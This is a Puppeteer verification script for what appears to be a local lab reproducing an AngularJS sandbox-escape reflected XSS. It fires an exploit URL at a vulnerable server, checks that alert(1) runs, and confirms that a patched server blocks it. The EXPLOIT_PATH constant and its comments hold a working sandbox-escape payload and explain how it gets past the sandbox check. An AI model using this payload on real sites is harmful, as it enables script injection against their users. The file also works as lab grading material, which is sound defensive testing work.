/**
 * Verify script for: Reflected XSS with AngularJS sandbox escape without strings
 *
 * Uses Puppeteer (headless Chromium) to:
 * 1. Navigate to the exploit URL on the vulnerable server (port 4900)
 * 2. Check that window.alert(1) was called
 * 3. Navigate to the secure server (port 4901) and verify alert is NOT called
 *
 * Console output is ASCII-only (PowerShell cp1252 safe).
 */

const puppeteer = require('puppeteer');

const VULN_URL = 'http://localhost:4900';
const SECURE_URL = 'http://localhost:4901';

// Exploit: official PortSwigger solution adapted for our server.
// The official URL uses `&` as statement separator (converted to `;` by server)
// and `toString().constructor.prototype.charAt=[].join` directly (which triggers
// isecfn in AngularJS 1.5.0 sandbox). We use an intermediate variable `sp` to
// bypass the sandbox check on direct prototype chain assignment.
// The `=1` at the end is stripped by the server (would cause lval error).
// Official: ?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
const EXPLOIT_PATH = '/?search=1&sp=toString().constructor.prototype;sp.charAt%3d%5b%5d.join;%5b1%5d%7corderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1';

let passed = 0;
let failed = 0;

function ok(msg) { console.log('[OK]   ' + msg); passed++; }
function fail(msg) { console.log('[FAIL] ' + msg); failed++; }

async function testVulnerable(browser) {
    console.log('\n=== Testing VULNERABLE server (port 4900) ===');

    const page = await browser.newPage();

    // Collect dialog events (alert calls)
    let alertFired = false;
    let alertMessage = '';
    page.on('dialog', async (dialog) => {
        alertFired = true;
        alertMessage = dialog.message();
        await dialog.accept();
    });

    // Collect console errors for debugging
    const consoleErrors = [];
    page.on('console', (msg) => {
        if (msg.type() === 'error') {
            consoleErrors.push(msg.text());
        }
    });

    const exploitUrl = VULN_URL + EXPLOIT_PATH;
    console.log('Navigating to: ' + exploitUrl);

    try {
        await page.goto(exploitUrl, { waitUntil: 'networkidle2', timeout: 15000 });
    } catch (e) {
        fail('Navigation failed: ' + e.message);
        await page.close();
        return;
    }

    // Wait a bit for AngularJS to bootstrap and evaluate ng-init
    await new Promise(r => setTimeout(r, 2000));

    // Check if alert was called
    if (alertFired) {
        ok('alert() was called on vulnerable server! message="' + alertMessage + '"');
        if (alertMessage === '1') {
            ok('alert message is "1" (correct: alert(1))');
        } else {
            fail('alert message is "' + alertMessage + '" but expected "1"');
        }
    } else {
        fail('alert() was NOT called on vulnerable server');
        if (consoleErrors.length > 0) {
            console.log('  Console errors:');
            for (const err of consoleErrors.slice(0, 5)) {
                console.log('    ' + err.substring(0, 200));
            }
        }
    }

    // Also check if charAt was overwritten (indicates exploit partially worked)
    try {
        const charAtTest = await page.evaluate(() => {
            return 'abc'.charAt(0);
        });
        if (charAtTest === 'abc') {
            ok('String.prototype.charAt was overwritten (returns full string instead of single char)');
        } else {
            console.log('  [info] charAt(0) of "abc" returned: "' + charAtTest + '"');
        }
    } catch (e) {
        console.log('  [info] Could not test charAt: ' + e.message);
    }

    await page.close();
}

async function testSecure(browser) {
    console.log('\n=== Testing SECURE server (port 4901) ===');

    const page = await browser.newPage();

    let alertFired = false;
    page.on('dialog', async (dialog) => {
        alertFired = true;
        await dialog.accept();
    });

    const exploitUrl = SECURE_URL + EXPLOIT_PATH;
    console.log('Navigating to: ' + exploitUrl);

    try {
        await page.goto(exploitUrl, { waitUntil: 'networkidle2', timeout: 15000 });
    } catch (e) {
        fail('Navigation to secure server failed: ' + e.message);
        await page.close();
        return;
    }

    await new Promise(r => setTimeout(r, 2000));

    if (alertFired) {
        fail('alert() was called on SECURE server (should NOT happen)');
    } else {
        ok('alert() was NOT called on secure server (correct)');
    }

    // Check that charAt was NOT overwritten
    try {
        const charAtTest = await page.evaluate(() => {
            return 'abc'.charAt(0);
        });
        if (charAtTest === 'a') {
            ok('String.prototype.charAt is intact on secure server (returns "a")');
        } else {
            fail('String.prototype.charAt was modified on secure server: "' + charAtTest + '"');
        }
    } catch (e) {
        console.log('  [info] Could not test charAt on secure: ' + e.message);
    }

    await page.close();
}

async function testNormalPage(browser) {
    console.log('\n=== Testing normal page (no exploit) ===');

    const page = await browser.newPage();
    let alertFired = false;
    page.on('dialog', async (d) => { alertFired = true; await d.accept(); });

    await page.goto(VULN_URL + '/?search=hello', { waitUntil: 'networkidle2', timeout: 15000 });
    await new Promise(r => setTimeout(r, 1500));

    // Check the page rendered correctly
    const title = await page.title();
    if (title === 'Search') {
        ok('Normal page renders with correct title "Search"');
    } else {
        fail('Normal page title is "' + title + '" instead of "Search"');
    }

    // Check that search value is displayed
    const bodyText = await page.evaluate(() => document.body.innerText);
    if (bodyText.includes('hello') || bodyText.includes('You searched for')) {
        ok('Page shows search results section');
    } else {
        fail('Page does not show search results');
    }

    if (alertFired) {
        fail('alert() fired on normal page (should not)');
    } else {
        ok('No alert on normal page (correct)');
    }

    await page.close();
}

(async () => {
    console.log('========================================');
    console.log('  AngularJS Sandbox Escape (without strings)');
    console.log('  Verify Script');
    console.log('========================================');

    let browser;
    try {
        browser = await puppeteer.launch({
            headless: 'new',
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--disable-dev-shm-usage',
                '--disable-gpu'
            ]
        });
    } catch (e) {
        console.log('[FAIL] Could not launch browser: ' + e.message);
        process.exit(1);
    }

    try {
        await testVulnerable(browser);
        await testSecure(browser);
        await testNormalPage(browser);
    } catch (e) {
        console.log('[FAIL] Unexpected error: ' + e.message);
        failed++;
    } finally {
        await browser.close();
    }

    console.log('\n========================================');
    console.log('  Results: ' + passed + ' passed, ' + failed + ' failed');
    console.log('========================================');

    if (failed === 0) {
        console.log('\nRESULT: SOLVED');
        process.exit(0);
    } else {
        console.log('\nRESULT: FAILED');
        process.exit(1);
    }
})();
